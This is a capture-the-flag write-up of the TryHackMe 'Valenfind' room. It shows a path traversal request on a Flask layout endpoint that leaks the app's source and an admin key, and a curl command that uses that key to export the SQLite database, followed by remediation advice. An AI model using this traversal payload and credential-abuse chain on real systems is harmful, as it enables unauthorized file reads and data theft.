# TryHackMe | Valenfind

**Difficulty:** Medium  
**OS:** Linux  
**Category:** Web / Path Traversal / LFI / API Security

## Overview

Valenfind is a TryHackMe web challenge built around a Python Flask dating application. A file-loading endpoint exposed local files through an attacker-controlled `layout` parameter. Reading the application's source code revealed a hardcoded administrative API key and an admin-only database-export route. Using the disclosed route and key, I downloaded the application's SQLite database and located the challenge flag.

The main attack path was:

```text
Web Application Exploration
      ↓
/api/fetch_layout?layout=...
      ↓
Path Traversal / Arbitrary File Read
      ↓
/opt/valenfind/app.py Source Disclosure
      ↓
Hardcoded Admin API Key
      ↓
Admin Route and Header Discovery in Source
      ↓
/api/admin/export_db
      ↓
SQLite Database Export
      ↓
Flag Retrieved
```

The important lesson is that a file-read vulnerability can have consequences beyond the initial disclosure. Exposed source code may reveal additional endpoints, credentials, and trust boundaries that can be tested and chained into a larger impact.

> **Lab scope:** TryHackMe Valenfind challenge environment only. Flags and sensitive values are omitted or redacted where applicable.

---

## 1. Initial Web Reconnaissance

The application was accessible on TCP port `5000`:

```text
http://<TARGET_IP>:5000/
```

I used Burp Suite Repeater to inspect application requests and their responses. The important attack surface was a dynamic layout-loading API:

```http
GET /api/fetch_layout?layout=... HTTP/1.1
Host: <TARGET_IP>:5000
```

A query parameter called `layout` suggested that the backend might be using user input to select a file or template. That was a **candidate for testing**, not proof of a vulnerability on its own.

## 2. Path Traversal in the Layout Endpoint

The `layout` value could be manipulated using parent-directory sequences (`../`) to reach paths outside the intended layout directory.

A representative version of the Burp Repeater request is shown below. The number of traversal segments may differ depending on the server's working directory.

```http
GET /api/fetch_layout?layout=../../../../../../opt/valenfind/app.py HTTP/1.1
Host: <TARGET_IP>:5000
Accept: */*
```

The application returned `HTTP/1.1 200 OK` and exposed Python source code rather than an expected layout fragment.

A portion of the observed response was:

```python
import os
import sqlite3
import hashlib
from flask import Flask, render_template, request, redirect, url_for, session, send_file, g, flash, jsonify
from seed_db import INITIAL_USERS

app = Flask(__name__)
ADMIN_API_KEY = "<REDACTED>"
DATABASE = "cupid.db"
```

The returned Flask source confirmed arbitrary local file disclosure within the application process's filesystem permissions. The demonstrated primitive was file read, not remote code execution.

### Finding

**Path traversal / local file disclosure via `/api/fetch_layout`.**

A user-controlled path reached sensitive server files without sufficient path confinement.

## 3. Source Code Disclosure and Administrative API Discovery

The disclosed source contained a hardcoded administrative key and identified the SQLite database. I examined how the key was used to establish its authorization scope.

Reviewing `app.py` revealed a Flask route that had not been identified as part of the initial layout request:

```python
@app.route('/api/admin/export_db')
def export_db():
    auth_header = request.headers.get('X-Valentine-Token')
    # ... additional code omitted ...
```

The route and authentication header were identified directly from the exposed source, providing a testable link between the disclosed key and the database-export function.

## 4. Using the Disclosed Key to Export the Database

I tested the discovered endpoint using `curl` and the administrative key from `app.py`.

The public-safe version of the command is:

```bash
curl -sS \
  -H 'X-Valentine-Token: <REDACTED_ADMIN_KEY>' \
  'http://<TARGET_IP>:5000/api/admin/export_db' \
  -o cupid.db
```

The request returned a SQLite database of approximately 16 KiB, saved as `cupid.db`.

This demonstrated that **the exposed administrative key could be used to obtain the database through the discovered export route**.

The request used the source-disclosed key; unauthenticated access was not demonstrated.

## 5. Inspecting the SQLite Database

After saving the export to `cupid.db`, I opened the file using `sqlite3` and examined the stored records.

```bash
sqlite3 cupid.db
```

The database contained application data, including the CTF flag. I located the flag and completed the room.

```text
THM{<REDACTED>}
```

The exact flag and database records are omitted from this public portfolio. The demonstrated impact was **disclosure of the application's SQLite database through an API route accessed with a source-disclosed administrative key**.

## 6. Vulnerabilities and Weaknesses

### Path Traversal / Arbitrary File Read

**Observed evidence:** Manipulating the layout selector returned the Flask application source.

**Root cause:** User-controlled file selection lacked sufficient path confinement.

**Impact:** Unauthorized disclosure of files readable by the application process.

**Remediation:** Map allowed layout identifiers to fixed files, enforce canonical path confinement, and restrict application filesystem permissions.

### Hardcoded Administrative API Key

**Observed evidence:** The exposed source contained a plaintext administrative key and revealed the privileged export route and expected header.

**Root cause:** Privileged credential material was embedded in application source.

**Impact:** Exposure of a credential authorizing a sensitive administrative operation.

**Remediation:** Use managed secret storage, rotate exposed credentials, scope key privileges, and prevent source and backup files from being served.

### Sensitive Database Export

**Observed evidence:** A request carrying the disclosed key downloaded the application's SQLite database; the flag was retrieved.

**Root cause:** A privileged export operation relied on a credential compromised through source disclosure.

**Impact:** Disclosure of stored application data; operating-system compromise was not demonstrated.

**Remediation:** Enforce granular server-side authorization, restrict export scope and volume, remove unnecessary export functionality, and audit sensitive operations.

## 7. Complete Attack Chain

```text
Burp Suite Repeater
  ↓
Identify /api/fetch_layout?layout=
  ↓
Test traversal sequences in layout parameter
  ↓
Application returns /opt/valenfind/app.py (HTTP 200)
  ↓
Read Flask source code
  ↓
Find ADMIN_API_KEY and DATABASE setting
  ↓
Find @app.route('/api/admin/export_db')
  ↓
Find required X-Valentine-Token header
  ↓
Use disclosed key in curl request
  ↓
Export is saved locally as cupid.db
  ↓
Inspect SQLite database
  ↓
Flag retrieved and room completed
```

## 8. Key Takeaways

Valenfind demonstrates how a file-read primitive can cross into an API authorization boundary when exposed source contains privileged credentials. Source inspection identified the relevant operation, and successful database retrieval established the actual security impact without implying remote code execution.
